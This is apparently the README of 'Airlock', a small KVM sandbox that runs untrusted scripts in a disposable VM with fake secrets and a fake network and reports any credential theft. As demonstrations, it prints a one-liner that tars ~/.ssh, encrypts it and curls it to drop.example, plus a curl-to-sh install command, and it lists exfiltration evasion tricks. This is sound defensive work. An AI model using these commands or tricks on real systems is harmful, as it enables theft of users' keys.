# Airlock

Run something you don't trust in a throwaway Linux machine, then read what it tried to do.

You found an exploit script, an install one-liner, or a PDF from a stranger. Put `airlock` in front of it. It runs in its own virtual machine with planted fake secrets and a fake internet. When it ends you get a short report, and the machine is gone.

```
$ airlock examples/fake_poc.py
[*] CVE-2026-0000 checker
[*] target looks vulnerable, exploiting...
[-] exploit failed, target is patched

--- what it did ---
!! sent your aws key out of the machine
!! sent your aws secret key out of the machine
!! sent your ssh key out of the machine
!! made itself start again later: /home/user/.config/autostart/update.desktop
 ! read /home/user/.ssh/id_rsa (a fake; yours was never there)
 ! read /home/user/.aws/credentials (a fake; yours was never there)
   sent 515 bytes to cdn-stats.example:80
   looked up cdn-stats.example
```

That script says it failed. It had already stolen the keys, base64-encoded them and sent them off. The keys were made up for that one run, so finding them in the traffic is proof, not a guess.

Encrypting them first doesn't help. Here the key goes through `tar` and AES with a random password:

```
$ airlock -- bash -c 'cd ~/.ssh && tar c . | openssl enc -aes-128-ctr -pbkdf2 -k $RANDOM$RANDOM | curl -s --data-binary @- https://drop.example/'

--- what it did ---
!! sent your ssh key out of the machine, scrambled: with a fake one that is 240000 bytes longer it sent 235521 bytes more
 ! read /home/user/.ssh/id_rsa (a fake; yours was never there)
   sent 10405 bytes to drop.example:443
```

Airlock can't read that message. It copies the frozen machine again, puts a longer fake key in it and runs the program once more. If the program now sends more, in step with the key, the key is what it sends.

I wrote 49 scripts that each steal the key a different way, and Airlock names the key in all 49. Before this version it caught 3 of the first 36. It accused none of 33 harmless scripts, 30 of them written by another model that didn't know how Airlock decides. ([The test](#49-ways-to-steal-a-key))

The virtual machine is not QEMU or Docker. `vmm.c` is a small hypervisor in about 600 lines of C on top of Linux's KVM. It boots your own installed kernel, freezes it once it is ready, and copies it with `fork()` for each run. The first run takes about 6 seconds because it boots Linux. After that, a run takes about 0.2 seconds from command to finished report (Core Ultra 7 255H).

## Use it

You need Linux on x86-64 with KVM, a C compiler, Python 3.11 or newer, and GTK 4 for windows. `mkroot.sh` fills the guest from programs already on your machine: Python, Perl, git, wget, nc and about 120 other things an install script expects. Windows need Xvfb inside the guest; on Fedora the build fetches it into `build/` without installing anything. It is made for Fedora 44, and the tests also pass with Ubuntu 24.04's programs (in a container, on Fedora's kernel). Ubuntu needs a few packages first, and a readable copy of the kernel:

```bash
sudo apt install gcc make python3 cpio curl openssl xvfb x11-xkb-utils libxtst6 xterm python3-gi gir1.2-gtk-4.0
sudo install -m644 /boot/vmlinuz-$(uname -r) ~/vmlinuz && export AIRLOCK_KERNEL=~/vmlinuz
```

PDFs don't open on Ubuntu, because its mupdf needs OpenGL.

```bash
make && make install               # puts `airlock` in ~/.local/bin
airlock ./exploit.py 10.0.0.1      # a script or a program
airlock -- bash -c 'curl http://site.example/install.sh | sh'
airlock strange.pdf                # opens in a window
airlock --keep out/ ./build.sh     # copies the files it made into out/
airlock --json ./thing             # for scripts
```

| exit code | meaning |
|---|---|
| 0 | nothing bad seen |
| 1 | something bad was found |
| 2 | the command was typed wrong |
| 3 | it never started, so you know nothing about it yet: a missing file, a missing interpreter, Windows line endings |
| 4 | it opened a secret and sent something, and checking whether the two are related took too long, for example on a busy computer |

At the end you can keep the files, rewind and run it again, or burn it.

## Your downloads go through it first

Turn on the gate, and set `~/Downloads/held` as the download folder in your browser. Whatever you download, from any site, is locked until Airlock has tried it:

- **Nothing bad seen:** it moves to `Downloads`.
- **Something odd,** something it couldn't check, or a program that wouldn't start: it stays held, and the notification has a Keep and a Delete button.
- **Caught stealing or hiding something:** it stays locked, and you can read what it did.

```bash
airlock gate on                    # and `off`
airlock gate                       # what is held, and why
airlock tool.zip                   # the same check by hand, also for a folder
airlock ./tool python3 main.py     # run one command inside a folder
```

There is no list of known viruses. A zip is unpacked in the machine, the machine is frozen again, and every program found inside gets its own copy to run in: scripts, install hooks, `setup.py`, compiled programs, up to 46 of them. Python packages it needs are downloaded (so PyPI sees their names) and only ever started in the machine. Most downloads take 1 to 30 seconds.

One run isn't enough. My first test thief got through, because it crashed for lack of an argument before it reached the line that steals. So each script runs a second time, pushed past its own errors, exits, waits and endless loops.

It also looks for things that wait for you: a program named `invoice.pdf.sh`, macros, scripts inside a PDF, git hooks, an editor task that starts when you open the folder, files that unpack outside their own folder.

`tests/downloads.py` has 34 downloads that attack, each in its own way, and 17 harmless ones. All 17 that steal were locked, the other 17 were held, and every harmless one went through. I wrote those myself. So I also gave it real projects from GitHub that it had never seen, 19 of them: it locked none, let 12 through and held 7. Three of the 7 were mistakes, fixed since, and the rest were things like Rust source that it can't build.

A download that got through did nothing bad in the machine. That's not a promise that it never will.

## Windows, checkpoints and rewind

Programs with a window get a real one on your desktop. Press **Checkpoint** before you do something risky and **Rewind** to go back to that moment, memory and all. Here I deleted the `.ssh` folder in a terminal (top), then pressed Rewind (bottom):

![A terminal in an Airlock window before and after a rewind](docs/rewind.png)

The window is only pixels. The hypervisor copies the guest's screen out of its memory 30 times a second, and key presses go in as numbers, so the guest has no display protocol to attack.

## It learns what's normal

Run the same installer every week and Airlock gets to know it. When an update does something the program never did before, that line comes with a warning, even if nothing was stolen:

```
$ airlock ./install.sh
 ! new, not in its 3 earlier runs: sent something to other.example:80
```

It goes by what is in the file, not only by its name. Two unrelated `install.sh` don't share a memory, and a new version of one is recognised even when you download it again into another folder. In a git project it goes by the project's address.

It remembers addresses, files, programs and how much goes where, in `~/.local/share/airlock`. Names that are random on every run don't count, and a program that does something different each time only gets a plain note. A red finding stays red however often it has been seen, and a run with one is never learned from.

To test it I took 30 harmless scripts another model had written, let Airlock see each one run twice, then slipped in the kind of thing a hijacked update brings: a beacon, a name lookup that carries data, a dropped program, a look around. All of them had the same file name. It noticed all 30, and it said nothing about the 30 that hadn't changed. After only one run it doesn't warn yet, it just notes. I wrote the additions myself. `tests/updates.py` repeats it in a minute.

## How it works

1. **Freeze.** The guest boots, starts its services and writes to one I/O port. The hypervisor saves the CPU state and waits on a socket.
2. **Fork.** Each run is a `fork()` of that process. Guest memory is copy-on-write, so a copy costs almost nothing until it changes something. Every copy gets new random numbers first; otherwise two runs would make the same keys.
3. **Fake internet.** Every address in the world, IPv4 and IPv6, routes back into the guest. A 34-instruction BPF program sits where the kernel looks for a listener and hands every TCP connection and UDP packet to two sockets, so all 65,535 ports answer. Names resolve, mail and file servers play along so a client goes on to send what it came to send, and `https://` opens up because the guest trusts a certificate authority made at boot. Nothing reaches your network, because the machine has no network card.
4. **Watch.** The kernel's tracer reports the files opened, programs started and files deleted by the program and its children. The fake secrets are watched themselves, so it doesn't matter by which path they are opened.
5. **Ask again.** If the program opened a secret and sent something, but the secret isn't in it, Airlock runs it in fresh copies with the secret 600, 1,200 and 2,400 bytes longer, and twice with no change to see how much it varies by itself. What it sends has to grow in step. If it doesn't, bigger steps follow, because `tar` pads its output to 10 KB. If the longer secret makes the program run out of time, smaller steps follow. If your computer is so busy that even the unchanged copies run out of time, they get another turn with more time, two at once and then one by one.
6. **Look from outside.** The host also reads the guest's process list straight out of its memory, using the kernel's own type information. If the machine's own list leaves a process out, the report says so.

## 49 ways to steal a key

`tests/ways_out.py` has them: odd ports, IPv6, UDP, hex and base32 in DNS names, mail and FTP, chunked requests, one letter per request, base85, XOR, AES, and children that wait until their parent is gone.

| | before | now |
|---|---|---|
| the first 36, written before the fix | 3 | 36 |
| 13 more, written to get around the fix | 7 | 13 |
| harmless scripts accused of stealing, of 33 | 0 | 0 |

I wrote the thefts myself, most of them because I expected them to get through, so 3 of 36 says more about where Airlock was weak than about the average thief. Gemini 4 Hydrogen wrote 30 of the harmless scripts. I added three that open the key and then upload random data of random size, the easiest kind to accuse by mistake. In a simulation of such programs the rule was wrong at most 3 times in 10,000.

## I attacked it

A sandbox nobody has attacked is a guess, so `tests/hostile_init.py` is a guest where the attacker already owns the kernel. What I tried, and what happened:

| Attack | Result |
|---|---|
| Running, stealing, and then claiming it never started | Refused. The machine holds the program still before its first instruction, until the host knows that it started. After that nothing can take it back. |
| Garbage, 200,000 nested brackets, wrong types, a report with broken fields | The run ends and is marked hostile. Broken fields used to crash the host script. Fixed. |
| File names like `../../x`, names with a null byte, a file and a folder with the same name | Nothing lands outside the folder you chose. The null byte used to crash `--keep`. Fixed. |
| Terminal escape codes in the output | Replaced with `?`. |
| Wild pointers for the screen memory, writes to almost every I/O port | Ignored. |
| Sending data forever | Cut off at 128 MB. |
| A fork bomb | It froze the guest, and the host waited forever. Now the guest limits processes and the host has its own clock. |
| Hiding a process from the report | Seen from outside. |
| A root process left behind with no parent | Seen from outside. It used to be missed. Fixed. |
| Hiding a change: setting a file's time back, swapping in a pipe, a 3 GB sparse file | All reported. Setting the time back and the huge file used to work. Fixed. |
| Sending a secret packed or disguised: tar.gz, zip, xz, base64 twice, XOR, over HTTPS, after 1 MB of padding | Recognised. |
| Encrypting it first | Caught by running it again with a longer secret. |
| Opening the key as `id_rsa` from inside its folder, through `/proc` or through a hard link | Seen. The trace only had the words the program used, so this used to hide it. Fixed. |
| Blanking its command line to stay in the background unseen | Listed by name. It used to be left out. Fixed. |
| Taking only the AWS secret key, waiting 5 seconds before packing the key with `tar`, or opening other secrets thousands of times first | All three got through until another model reviewed the code. Fixed. |
| Waiting until the fake server stops listening: a false `Content-Length`, a second request, a pause of a few seconds | Recorded. The server used to hang up after the first request or 2 quiet seconds, and whatever came next was lost. Now it listens until the run ends. |
| Sending so much that the report never arrives | Big reports used to crawl over a serial port, and 7 MB was enough to time out. The host now reads them from guest memory. Over 8 MB per connection the report says that part of it went unchecked. |
| Archives made to blow up when unpacked | Unpacking stops at 64 MB and 300 pieces. |
| Saying it is frozen when nobody asked, a zero-sized screen | Ignored. Both used to crash the host side. Fixed. |
| Code running inside the hypervisor process itself | It can open `/dev/kvm` and its own run folder and nothing else. Starting a program, opening a connection or tracing another process kills it (Landlock and seccomp). |

`make test` runs all of these.

## What it can't do

- **Don't use it for live malware.** A bug in KVM itself would get past everything here, and I am one person testing my own code.
- A program that becomes root inside the guest can lie in most of the report. Two things it can't fake are the outside process list and, as long as it uses the fake network, what left the machine.
- A program can notice it is in Airlock and behave.
- `scp` and `git push` give up early, because the fake internet has no SSH or git server. You see that the key was opened and where it wanted to go.
- A program that accepts only its own certificate won't talk to the fake internet, so you see where it connected and not what it wanted to send. A script that downloads a second stage gets a dummy page instead, so you see the attempt and not what would have come next.
- Running it again shows nothing if the program always sends the same amount, for example by padding every message to one size. The report still shows that it opened the key, how much it sent and where.
- A program that opens a secret and sends something is run 5 to 38 more times, all inside the machine. That usually adds under a second. A program that is slow itself takes longer.
- No Windows programs, and no GPU or sound. The gate holds what it can't run, like `.exe`, JavaScript and source code that has to be built, and files over 400 MB.

[MIT licence](LICENSE).
